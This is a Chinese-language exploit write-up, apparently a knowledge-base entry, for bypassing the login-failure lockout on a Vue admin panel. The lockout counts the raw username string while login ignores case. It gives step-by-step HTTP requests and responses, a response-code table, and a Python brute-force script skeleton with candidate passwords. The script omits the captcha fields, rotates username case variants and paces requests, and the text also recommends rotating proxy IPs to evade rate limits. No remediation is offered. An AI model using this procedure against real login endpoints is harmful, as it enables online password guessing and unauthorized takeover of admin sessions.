# 管理后台登录失败锁定「按原始用户名字符串计数」→ 大小写变体绕过

入口：`POST https://<ADMIN_HOST>/api/auth/login`（JSON，Vue 管理后台，前端 v1.0.565 系）

## 结论先行

- 锁定计数器 key = **请求 body 里的 username 原样字符串**（区分大小写）。
- 账号查找 / 口令校验 = **大小写不敏感**（`Admin`、`ADMIN` 与 `admin` 指向同一账号）。
- 结果：同一账号的每一种大小写写法各有一个独立的失败计数窗口，主写法被锁不影响变体。
- 5 字母账号 → 2^5 = 32 种写法；每写法 6-10 次/15min → 单账号约 **190-320 次/15min**（约 30-50 倍放大）。
- 叠加同接口的「验证码字段可省略」缺陷（见 kb#656）后，登录接口仅剩口令强度一道防线。

## 前置条件

- 目标可达（HTTPS，可能在 Cloudflare 之后）。
- 无需任何凭据 / 登录态。
- 验证码参数可按同接口既有结论省略：`captcha_id: ""`、`captcha_code: ""`、`totp_code: ""`。
- 建议备可轮换出口 IP 的代理池（存在独立的 IP 级限流，见步骤 5）。

## 步骤 1：基线 —— 确认单账号锁定存在

```http
POST /api/auth/login HTTP/1.1
Host: <ADMIN_HOST>
Content-Type: application/json
User-Agent: <浏览器 UA>

{"username":"admin","password":"wrong-pass-1","captcha_id":"","captcha_code":"","totp_code":""}
```

```json
200 {"code":1003,"data":null,"msg":"用户名或密码错误"}
```

间隔 8-12s 重复同一 username，约第 6 次：

```json
200 {"code":1007,"data":null,"msg":"登录失败次数过多，请15分钟后再试"}
```

## 步骤 2：核心判据 —— 锁定期间换大小写变体

保持 admin 已 1007 的锁定态，只改 username：

```json
{"username":"Admin","password":"wrong-pass-1","captcha_id":"","captcha_code":"","totp_code":""}
→ {"code":1003,"msg":"用户名或密码错误"}      ← 锁未生效，口令校验照常执行
{"username":"ADMIN", ...}  → code=1003
{"username":"adMIN", ...}  → code=1003
{"username":"aDMin", ...}  → code=1003
```

**判据**：同一时间窗内 `admin` 返回 1007，而 `Admin/ADMIN/...` 返回 1003 → 锁定 key 是原始字符串而非账号。

## 步骤 3：交叉验证 A —— 变体自己也会锁定（证明解析到同一真实账号）

对 `username=Admin` 单独累计错误口令（间隔 8-12s）：

```
Admin #1 code=1003 → #2 code=1007   ← 会锁
aDMin #1,#2 code=1003 → #3 code=1007
```

若变体永远不锁，则可能压根不解析到账号，放大结论不成立。

## 步骤 4：交叉验证 B —— 不存在用户 / 非大小写变体永不锁定

```
username=zz_nouser_9137q            ×7  → 全 code=1003，无 1007
username="admin "（尾空格）          ×9  → 全 code=1003
username="admin\t"（Tab）            ×9  → 全 code=1003
username="ａｄｍｉｎ"（全角）         ×9  → 全 code=1003
```

结论：后端未做 trim / Unicode 归一化，可轮换的写法只有大小写组合（另见下节「参数形态」）。
这两组对照同时排除「任何字符串都会被锁」的替代解释。

## 步骤 5：速率瓶颈 —— IP 级 429

```
请求间隔 3.5s → 第 6 次起 {"code":429,"msg":"请求过于频繁，请稍后再试"}
换出口 IP（代理池 rotate）后，10s 间隔、5 个变体、21 次请求 → 零 429、零 1007
```

429 与账号锁定是两层独立机制：429 按出口 IP，1007 按 username 字符串。

## 参数形态的边界（实测）

| 形态 | 结果 |
|------|------|
| `username` 为 list 或 object（`["admin"]` / `{"username":"admin"}`） | `code=1008` 参数错误 |
| 空串 captcha 字段 | 正常进入口令校验（沿用 kb#656） |
| 不存在用户名 | 恒 1003，不锁 |

## 响应码字典

| code | 含义 | 判定价值 |
|------|------|----------|
| 0 | 登录成功（data 含 token） | 命中 |
| 1003 | 用户名或密码错误 | 口令校验已执行；当前写法还有配额 |
| 1007 | 登录失败次数过多，请15分钟后再试 | 该**写法**的计数窗口用尽，换大小写 |
| 1008 | 参数错误 | username 类型/结构不对 |
| 429 | 请求过于频繁 | IP 级限流，换出口 |
| 1011 | 验证码错误 | 走了验证码分支（未省略 captcha 字段 / 已修复） |

## 复现脚本骨架

```python
import time, random, requests

URL = "https://<ADMIN_HOST>/api/auth/login"
CANDIDATES = ["Poppnmtm@123", "Admin@8888", "P@ssw0rd", "admin2024", "admin2026"]

def variant(u, i):
    # 第 i 个大小写组合：用 i 的二进制位决定每个字符大小写
    return "".join(c.upper() if (i >> k) & 1 else c.lower() for k, c in enumerate(u))

u = "admin"
i = 0
for pw in CANDIDATES:
    v = variant(u, random.randrange(2 ** len(u)))   # 或顺序：variant(u, i)
    body = {"username": v, "password": pw, "captcha_id": "", "captcha_code": "", "totp_code": ""}
    r = requests.post(URL, json=body, timeout=15, proxies={"http": None, "https": None})
    print(v, pw, r.json().get("code"), r.json().get("msg"))
    time.sleep(10)          # < 3.5s 会吃 429
```

## 影响

登录接口的两层反自动化防护（验证码、失败锁定）同时失效，仅剩口令强度阻止在线口令猜测；
对弱口令管理后台相当于把 6 次/15min 的预算扩到 30-50 倍，使在线爆破在可行时间内成立。
实操建议：按变体轮转 + 10s 间隔，每个写法约 6 次后切下一个；命中 code=0 即取得管理会话。

## 常见失败原因

- 目标后端口令校验本身大小写敏感，或用户名在写入时被规范化（如统一小写后再计数）→ 变体不命中账号，永远 1003 且自身也不锁。
- 目标对 username 先 trim/lower 再计数 → 只有尾空格等变体可绕，且需重新验证（本条目标实测 trim 变体不命中账号）。
- 间隔过密先吃 429，误判为"锁定绕过失败"：先降速或换出口 IP。
- 用不存在的用户名做对照却看到 1007 → 说明该实例对任意串都计数锁定，不能推出账号维度结论。
